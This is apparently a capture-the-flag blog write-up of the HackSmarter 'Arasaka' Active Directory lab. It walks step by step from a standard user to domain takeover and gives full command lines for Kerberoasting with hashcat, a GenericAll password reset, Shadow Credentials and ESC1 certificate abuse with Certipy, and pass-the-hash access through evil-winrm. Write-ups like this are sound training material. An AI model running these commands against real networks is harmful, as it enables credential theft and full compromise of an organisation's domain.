---
title: HackSmarter - Arasaka
author: NeoVirex
categories: [CTF]
tags: [CTF, HackSmarter ]
render_with_liquid: false
media_subpath: /images/hacksmarter/hacksmarter_arasaka
image:
  path: room.webp

description: "An Active Directory penetration testing lab focused on domain enumeration, Kerberos attacks, and privilege escalation. The challenge involves abusing misconfigured AD permissions, Shadow Credentials, Targeted Kerberoasting, and vulnerable AD CS certificate templates (ESC1) to gain higher privileges and ultimately compromise the domain."
---

## HackSmarter – Active Directory Walkthrough - Arasaka
### Objective and Scope
You are a member of the Hack Smarter Red Team. This penetration test will operate under an assumed breach scenario, starting with valid credentials for a standard domain user, faraday.

The primary goal is to simulate a realistic attack, identifying and exploiting vulnerabilities to escalate privileges from a standard user to a Domain Administrator.

```
faraday

hacksmarter123
```
## 1. Initial Information

Starting credentials:

```text
Username: faraday
Password: hacksmarter123
```

Target information: Domain  hacksmarter.local , Domain Controller = DC01 , OS = Windows Server 2022 

## 2. Reconnaissance

I started with Nmap to identify the exposed services.

Important discovered ports:

```
PORT      STATE SERVICE       REASON          VERSION
53/tcp    open  domain        syn-ack ttl 126 Simple DNS Plus
88/tcp    open  kerberos-sec  syn-ack ttl 126 Microsoft Windows Kerberos (server time: 2026-12-06 00:58:51Z)
135/tcp   open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
139/tcp   open  netbios-ssn   syn-ack ttl 126 Microsoft Windows netbios-ssn
389/tcp   open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Subject Alternative Name: othername: 1.3.6.1.4.1.311.25.1:<unsupported>, DNS:DC01.hacksmarter.local
| Issuer: commonName=hacksmarter-DC01-CA/domainComponent=hacksmarter
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-06T00:41:43
| Not valid after:  2027-12-06T00:41:43
| MD5:     c092 7efc 82f8 6bb3 0aff c2ec e1ac 65b7
| SHA-1:   9bfe 3da1 4a6a 8471 5ffa 94fe 4fd4 3841 58af 8d81
| SHA-256: 8bd6 b0a7 a789 4b25 37f7 8188 068b e65b e0c7 b237 0ec6 fd00 2bc1 10a1 7d79 4306
| -----BEGIN CERTIFICATE-----
| MIIGWjCCBUKgAwIBAgITaQAAAAO2rr2Wlx/XDAAAAAAAAzANBgkqhkiG9w0BAQsF
| ADBSMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGzAZBgoJkiaJk/IsZAEZFgtoYWNr
...
| 0z/Lz6S+QAiWnuNtmfTUGcshVY93ja0BXXjIMVVRlxmSkvh9fgA5h4y0X3PjHQ==
|_-----END CERTIFICATE-----
445/tcp   open  microsoft-ds? syn-ack ttl 126
464/tcp   open  kpasswd5?     syn-ack ttl 126
593/tcp   open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
636/tcp   open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
| ssl-cert: Subject: commonName=DC01.hacksmarter.local
| Issuer: commonName=hacksmarter-DC01-CA/domainComponent=hacksmarter
| Public Key type: rsa
| Public Key bits: 2048
| Signature Algorithm: sha256WithRSAEncryption
| Not valid before: 2026-12-06T00:41:43
| Not valid after:  2027-12-06T00:41:43
| SHA-256: 8bd6 b0a7 a789 4b25 37f7 8188 068b e65b e0c7 b237 0ec6 fd00 2bc1 10a1 7d79 4306
| -----BEGIN CERTIFICATE-----
| MIIGWjCCBUKgAwIBAgITaQAAAAO2rr2Wlx/XDAAAAAAAAzANBgkqhkiG9w0BAQsF
| ADBSMRUwEwYKCZImiZPyLGQBGRYFbG9jYWwxGzAZBgoJkiaJk/IsZAEZFgtoYWNr
...
| 0z/Lz6S+QAiWnuNtmfTUGcshVY93ja0BXXjIMVVRlxmSkvh9fgA5h4y0X3PjHQ==
|_-----END CERTIFICATE-----
|_ssl-date: TLS randomness does not represent time
3268/tcp  open  ldap          syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
3269/tcp  open  ssl/ldap      syn-ack ttl 126 Microsoft Windows Active Directory LDAP (Domain: hacksmarter.local, Site: Default-First-Site-Name)
3389/tcp  open  ms-wbt-server syn-ack ttl 126 Microsoft Terminal Services
|_ssl-date: 2026-12-06T01:00:31+00:00; -1s from scanner time.
| rdp-ntlm-info:
|   Target_Name: HACKSMARTER
|   NetBIOS_Domain_Name: HACKSMARTER
|   NetBIOS_Computer_Name: DC01
|   DNS_Domain_Name: hacksmarter.local
|   DNS_Computer_Name: DC01.hacksmarter.local
|   DNS_Tree_Name: hacksmarter.local
|   Product_Version: 10.0.20348
|_  System_Time: 2026-12-06T00:59:52+00:00
5985/tcp  open  http          syn-ack ttl 126 Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
|_http-title: Not Found
9389/tcp  open  mc-nmf        syn-ack ttl 126 .NET Message Framing
49664/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
49669/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
51660/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
61436/tcp open  ncacn_http    syn-ack ttl 126 Microsoft Windows RPC over HTTP 1.0
61437/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
61449/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
61463/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
61484/tcp open  msrpc         syn-ack ttl 126 Microsoft Windows RPC
```
The results confirmed that the target was an Active Directory Domain Controller.

## 3. Active Directory Enumeration

I created a custom Bash enumeration script to automate DNS, SMB, LDAP, RPC, Kerberos, AD CS, and BloodHound enumeration.

I also collected domain information using BloodHound:

```bash
bloodhound-python -d hacksmarter.local -u faraday -p '<PASSWORD>' -ns 10.1.1.212 -dc DC01.hacksmarter.local -c DCOnly --zip
```

## 4. Kerberoasting – alt.svc

I used NetExec to identify Kerberoastable accounts:

```bash
nxc ldap hacksmarter.local -u faraday -p '<PASSWORD>' --kerberoasting Kerberoastables.txt
```

The enumeration identified `alt.svc` and returned its TGS hash.

I cracked the hash using Hashcat:

```bash
hashcat -m 13100 -a 0 Kerberoastables.txt /usr/share/wordlists/rockyou.txt
```

Password recovered

```text
alt.svc : ***[REDACTED]
```

## 5. Abusing GenericAll – Yorinobu

BloodHound revealed that `alt.svc` had **GenericAll** permissions over `yorinobu`.

I abused this permission to reset Yorinobu's password:

```bash
bloodyAD --host 10.1.1.212 -d hacksmarter.local -u alt.svc -p '<ALT_PASSWORD>' set password yorinobu '<NEW_PASSWORD>'
```

The password reset was successful.

## 6. Shadow Credentials – Soulkiller.svc

Further BloodHound analysis revealed that `yorinobu` had **GenericWrite** permissions over `Soulkiller.svc`.

This allowed us to abuse the `msDS-KeyCredentialLink` attribute through Shadow Credentials.

I used Certipy:

```bash
certipy shadow auto -u 'yorinobu@hacksmarter.local' -p '<YORINOBU_PASSWORD>' -account 'soulkiller.svc' -dc-ip 10.1.1.212
```

Certipy successfully obtained a TGT and retrieved the NT hash of `Soulkiller.svc`.

I verified the hash using NetExec:

```bash
nxc ldap hacksmarter.local -u soulkiller.svc -H '<SOULKILLER_NT_HASH>'
```

Authentication was successful.

## 7. Targeted Kerberoasting

I continued with Targeted Kerberoasting using Yorinobu's credentials:

```bash
./targetedKerberoast.py -v -d hacksmarter.local -u yorinobu -p '<YORINOBU_PASSWORD>' -o Kerberoastables-new.txt
```

The tool successfully retrieved hashes for `alt.svc` and `Soulkiller.svc`.

It temporarily added an SPN to `Soulkiller.svc`, requested its service ticket, and removed the SPN afterward.

## 8. AD CS – ESC1

Next, I enumerated Active Directory Certificate Services using Certipy.

The results identified a vulnerable certificate template:

```text
Template: AI_Takeover

Vulnerability: ESC1

Enrollee supplies subject and template
allows client authentication.
```

The template allowed an authorized enrollee to supply an alternative identity.

### Requesting the Certificate

I used the compromised `Soulkiller.svc` account to request a certificate for:

`THE_EMPEROR@hacksmarter.local`

```bash
certipy req -username 'soulkiller.svc@hacksmarter.local' -hashes '<SOULKILLER_NT_HASH>' -ca 'hacksmarter-DC01-CA' -target 'DC01.hacksmarter.local' -dc-ip 10.1.1.212 -template 'AI_Takeover' -upn 'THE_EMPEROR@hacksmarter.local'
```

The certificate was successfully issued and saved as a PFX file.

### Certificate Authentication

I authenticated using the generated certificate:

```bash
certipy auth -pfx the_emperor_10.pfx -dc-ip 10.1.1.212
```

I selected the UPN identity:

```text
THE_EMPEROR@hacksmarter.local
```

Certipy successfully obtained a TGT and retrieved the NT hash for `the_emperor`.

## 9. Evil-WinRM Access

Using the retrieved NT hash, I established a remote PowerShell session:

```bash
evil-winrm -i 10.1.1.212 -u the_emperor -H 'EMPEROR_NT_HASH'
```

The connection was successful.

I checked the account's privileges:

```powershell
whoami /priv
```

Several powerful privileges were enabled, including `SeDebugPrivilege`, `SeBackupPrivilege`, and `SeImpersonatePrivilege`.

I then navigated to the Administrator Desktop:

```powershell
cd C:\Users\Administrator\Desktop
ls
```

The `root.txt` file was present.

Finally, I retrieved the flag:

```powershell
cat root.txt
```

```text
[ROOT FLAG REDACTED]
```

## 10. Conclusion

This machine demonstrated how multiple Active Directory weaknesses can be chained together to compromise a domain.

The attack path was:

- faraday
- Kerberoasting: alt.svc
- GenericAll: yorinobu
- Shadow Credentials: Soulkiller.svc
- Targeted Kerberoasting
- AD CS ESC1: AI_Takeover
- Certificate Authentication
- the_emperor
- Evil-WinRM
- root.txt


**Key techniques:** Kerberoasting, BloodHound, GenericAll, GenericWrite, Shadow Credentials, Targeted Kerberoasting, and AD CS ESC1.